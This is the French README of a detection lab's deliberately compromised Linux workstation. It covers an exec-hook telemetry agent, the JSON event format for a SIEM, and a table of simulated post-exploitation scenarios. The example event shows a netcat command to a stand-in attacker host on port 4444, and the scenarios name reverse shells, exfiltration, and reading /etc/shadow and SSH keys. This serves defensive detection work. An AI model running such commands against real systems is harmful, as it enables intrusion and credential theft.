# Poste observé (`poste_default`)

Poste de travail Linux ordinaire, supposé déjà compromis. Il sert à produire de
la matière de télémétrie hôte pour le SIEM : exécution de processus et
connexions sortantes, là où les cibles SSH et web ne donnent que des logs
d'authentification et d'accès.

## L'agent

Un agent léger (`agent.py`) tourne comme processus principal du conteneur. Il
écrit une ligne JSON par évènement dans `/var/log/lab/poste/agent.jsonl` (vu
par le SIEM sous `/var/log/lab/`, voir `contracts/lab.md`), à partir de deux
sources :

- **le hook d'exec** (`exec_hook.c`), chargé dans chaque processus du poste
  via `/etc/ld.so.preload` : son constructeur envoie pid/ppid/uid/exe/cmdline
  à l'agent par une socket Unix (`/run/poste-agent/exec.sock`) dès l'exec,
  avant même que la commande ait fini de s'exécuter ;
- **le sondage de `/proc`** (toutes les 0,2 s), qui reste le filet de
  secours : binaires statiques (non concernés par `ld.so.preload`) et
  connexions sortantes.

Sans le hook, l'agent ratait la plupart des commandes de post-exploitation :
beaucoup durent une poignée de millisecondes, bien moins que l'intervalle de
sondage. Le hook les attrape toutes, le sondage ne sert plus qu'en filet de
secours pour ce qui lui échappe (binaires statiques) et pour les connexions.

La logique pure (diff de processus, lecture de `/proc/net/tcp`, décodage d'un
datagramme du hook) vit dans `lib/poste_agent.py` et `lib/host_telemetry.py`,
et elle est testée (`lib/tests/test_poste_agent.py`). Le constructeur C
lui-même (`exec_hook.c`) n'a qu'une seule partie pure, testée pour de vrai en
compilant le code réel (`lab/tests/test_exec_hook_format.py`) : le formatage
du datagramme. Le reste (lecture de `/proc/self/*`, socket, boucle de
sondage côté agent) est la coquille non testable, vérifiée par
`tests/integration_test.sh`.

Pour les connexions courtes (beacon, téléchargement) qui s'ouvrent et se
ferment entre deux sondages, l'agent retient aussi les sockets en cours de
fermeture ou récemment fermés (`FIN_WAIT`, `TIME_WAIT`, `CLOSE_WAIT`), qui
persistent assez longtemps pour être vus au sondage suivant.

### Pourquoi pas `auditd`

On a envisagé de remplacer l'agent par `auditd` (audit au niveau des appels
système). Décision : non adopté. Le sous-système d'audit du noyau est global
à l'hôte et n'est pas cloisonné par conteneur ; faire tourner `auditd` dans
la cible imposerait le mode privilégié et interférerait avec l'audit de la
machine hôte, ce qui casserait l'isolation du labo. Le hook d'exec couvre le
même besoin (voir chaque commande, même brève) sans quitter le conteneur ni
demander de privilège : `LD_PRELOAD` est un mécanisme ordinaire de l'éditeur
de liens dynamique, pas un accès au système de l'hôte.

## Format de `agent.jsonl` (validé par le domaine A)

Une ligne JSON par évènement. Le format est décrit dans `contracts/lab.md`
(section « Télémétrie de `cible-poste` »). Si la cible passe à `auditd`, de
nouveaux champs peuvent s'ajouter : à revoir alors avec le domaine A.

Champs communs : `type`, `timestamp_ms` (epoch ms UTC), `host`.

Processus (`new_process`) :

```json
{"type":"new_process","timestamp_ms":1760000000000,"host":"cible-poste","pid":4242,"ppid":1,"user":"victime","exe":"/bin/nc","cmdline":"nc attaquant 4444 -w 3"}
```

Connexion sortante (`outbound_conn`) :

```json
{"type":"outbound_conn","timestamp_ms":1760000000500,"host":"cible-poste","pid":4242,"proc":"nc","dest_ip":"10.10.0.66","dest_port":4444,"proto":"tcp"}
```

## Scénarios de post-exploitation

Lancés sur le poste (`runs_on: cible-poste`), ils simulent l'activité d'un
attaquant qui a déjà un pied sur la machine. Bénins et confinés au réseau isolé :
ils n'atteignent jamais que la machine attaquante, qui écoute via `attacker/sink.py`.

| Scénario | MITRE | Produit |
|---|---|---|
| `host_recon` | T1082 | `new_process` (id, uname, cat /etc/passwd…) |
| `network_discovery` | T1016 | `new_process` (ip, ss, voisins ARP, resolv.conf) |
| `credential_access` | T1552.001 | `new_process` (/etc/shadow, clés SSH, historique) |
| `privilege_escalation` | T1548.001 | `new_process` (SUID, sudo -l, sudoers) |
| `suspicious_download` | T1105 | `new_process` (curl, chmod) |
| `reverse_shell` | T1059.004 | `outbound_conn` vers l'attaquant (nc) |
| `lateral_movement` | T1021.004 | `outbound_conn` (tentative SSH vers un autre hôte) |
| `c2_beacon` | T1071.001 | `outbound_conn` répétées (beaconing HTTP) |
| `data_exfil` | T1048.003 | `outbound_conn` (nc, fausse archive) |
| `defense_evasion` | T1070.003 | `new_process` (truncate, shred, touch sur un bac à sable) |
| `persistence_cron` | T1053.003 | `new_process` (crontab) |

Les scripts sont dans `postex/`. Chaque faux mot de passe est factice et réservé
au labo.
